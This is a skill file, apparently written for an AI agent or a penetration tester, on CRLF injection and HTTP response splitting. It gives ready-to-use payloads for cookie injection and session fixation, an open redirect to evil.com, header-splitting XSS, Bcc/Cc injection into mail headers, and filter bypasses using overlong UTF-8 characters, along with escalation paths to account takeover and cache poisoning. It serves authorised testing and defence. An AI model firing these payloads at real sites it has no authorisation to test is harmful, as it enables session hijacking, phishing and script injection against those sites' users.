---
name: crlf-injection
description: "CRLF injection / HTTP response splitting. Use when input is reflected into a response header (Location, Set-Cookie) and %0d%0a isn't stripped."
metadata:
  user-invocable: "true"
---

# CRLF Injection

## Shortcut
On any param reflected into a response header (redirect `Location`, `Set-Cookie`, custom headers), inject `%0d%0a` + your own header. If it splits, you can set cookies (session fixation), inject a body (XSS), add a `Location` (open redirect), or poison a cache. Confirm by seeing your injected header in the raw response.

## Detection
- Inject `%0d%0aX-CRLF-Test:injected` into the param, view the raw response for a new `X-CRLF-Test` header.
- False positives: value reflected in the body (that's XSS, not CRLF) or the server URL-encodes `%0d%0a` back to literal text. Needs the newline to appear as a real header break in the raw bytes.

## Payloads
Header / cookie injection (session fixation):
```
param=val%0d%0aSet-Cookie:%20sessionid=attacker
```
Open redirect:
```
param=val%0d%0aLocation:%20https://evil.com
```
Body injection -> XSS (split headers, add length + HTML):
```
%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg%20onload=alert(document.domain)>%0d%0a0%0d%0a
```

Mail headers (contact, invite, share and "send to a friend" forms: name, subject or sender goes into a mail's header):
```
subject=Hello%0d%0aBcc:%20second-address-of-yours@example.com
email=first@example.com%0aCc:second@example.com
```
Proof: the mail arrives at your second address too. Only addresses of yours, one mail per try. JSON bodies: `\r\n` in the string.

## Bypasses
- `\r`/`\n` filtered: try `%0d%0a`, `%0a`, `%0d`, `%23%0d%0a`, or just `%0a` (some stacks accept LF-only).
- UTF-8 overlong / char-stripping (Firefox): `嘊` (`%E5%98%8A`) -> `%0A`, `嘍` (`%E5%98%8D`) -> `%0D`:
```
%E5%98%8A%E5%98%8DSet-Cookie:%20x=1
```

## Escalation & Impact
- Set-Cookie -> session fixation -> ATO. Injected body -> reflected XSS -> session theft.
- `Location` injection -> open redirect/phishing; with cache poisoning, persist the XSS/redirect for all users.
- Also enables HTTP request splitting on HTTP/2 downgrades (chain into smuggling).

## Tools
- Burp Repeater (view raw response), Collaborator for cache-poisoning confirmation.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CRLF%20Injection
- https://owasp.org/www-community/vulnerabilities/CRLF_Injection
